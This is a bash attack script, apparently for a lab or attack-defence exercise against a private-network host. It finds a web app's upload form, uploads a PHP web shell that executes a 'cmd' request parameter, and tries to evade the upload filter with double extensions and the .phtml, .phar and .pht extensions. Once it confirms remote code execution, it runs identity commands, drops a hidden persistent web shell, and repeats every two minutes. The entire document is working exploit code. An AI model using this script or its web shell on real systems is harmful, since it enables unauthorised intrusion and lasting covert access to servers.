#!/bin/bash
T="http://172.20.0.10"
UA="Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0"
log(){ echo "[$(date +%H:%M:%S)] $*"; }

SHELL_SRC='<?php if(isset($_REQUEST["cmd"])){echo "<pre>";system($_REQUEST["cmd"]);echo "</pre>";} ?>'

wait_up(){
  for i in $(seq 1 120); do
    curl -s -m 4 -o /dev/null "$T/" 2>/dev/null && return 0
    sleep 3
  done
  return 1
}

discover(){
  local page action field
  page=$(curl -s -m 6 -A "$UA" "$T/" 2>/dev/null)
  action=$(printf '%s' "$page" | grep -oiE "action=[\"']?[a-z0-9_./-]+" | head -1 | sed -E "s/action=[\"']?//I")
  field=$(printf '%s' "$page" | grep -oiE "type=[\"']?file[\"']?[^>]*name=[\"']?[a-z0-9_]+|name=[\"']?[a-z0-9_]+[\"']?[^>]*type=[\"']?file" \
          | grep -oiE "name=[\"']?[a-z0-9_]+" | head -1 | sed -E "s/name=[\"']?//I")
  [ -z "$action" ] && action="upload.php"
  [ -z "$field" ]  && field="avatar"
  ACTION="$action"; FIELD="$field"
}

up(){ curl -s -m 8 -A "$UA" -F "${FIELD}=@${3};type=${2};filename=${1}" "$T/$ACTION" 2>/dev/null; }

saved_path(){ printf '%s' "$1" | grep -oE "uploads/[A-Za-z0-9_.-]+" | head -1; }

verify_rce(){
  curl -s -m 8 -A "$UA" "$T/$1?cmd=echo%20$2" 2>/dev/null | grep -q "$2"
}

attack_once(){
  discover
  log "recon: action=$ACTION field=$FIELD"

  echo "hello" > /tmp/t.jpg
  R=$(up "avatar.jpg" "image/jpeg" /tmp/t.jpg)
  BP=$(saved_path "$R"); log "baseline jpg -> ${BP:-?}"

  printf '%s' "$SHELL_SRC" > /tmp/s.php
  R=$(up "shell.php" "image/jpeg" /tmp/s.php)
  if printf '%s' "$R" | grep -qiE "BLOCK_PHP|tu choi|403"; then log "shell.php -> BI CHAN (nhu mong doi)"; fi

  R=$(up "shell.php.jpg" "image/jpeg" /tmp/s.php)
  P=$(saved_path "$R")
  if [ -n "$P" ] && verify_rce "$P" "DXMARK$$"; then
    log "double-ext RCE (hiem)"; RCE_PATH="$P"; return 0
  fi

  local n; n="av_$(date +%s)_$RANDOM"
  for ext in phtml phar pht; do
    R=$(up "${n}.${ext}" "image/jpeg" /tmp/s.php)
    P=$(saved_path "$R")
    [ -z "$P" ] && P="uploads/${n}.${ext}"
    if verify_rce "$P" "RCE${RANDOM}OK"; then
      log "BYPASS .$ext THANH CONG -> RCE tai $P"
      RCE_PATH="$P"; return 0
    fi
  done
  log "khong upload duoc webshell thuc thi (co the he A da duoc VA)"
  return 1
}

post_exploit(){
  local M="PWNED_$RANDOM"
  log "post-exploit: $(curl -s -m 8 -A "$UA" "$T/$RCE_PATH?cmd=id;whoami;echo%20$M" 2>/dev/null | tr -d '\n' | tail -c 200)"
  local b=".sys_$(date +%s).phtml"
  curl -s -m 8 -A "$UA" --data-urlencode "cmd=printf '%s' '$SHELL_SRC' > /var/www/html/uploads/$b" "$T/$RCE_PATH" >/dev/null 2>&1
  log "persistence: tha $b"
}

log "=== attacker start -> $T ==="
wait_up || { log "target khong len"; }
while true; do
  RCE_PATH=""
  if attack_once && [ -n "$RCE_PATH" ]; then
    post_exploit
  fi
  sleep 120
done
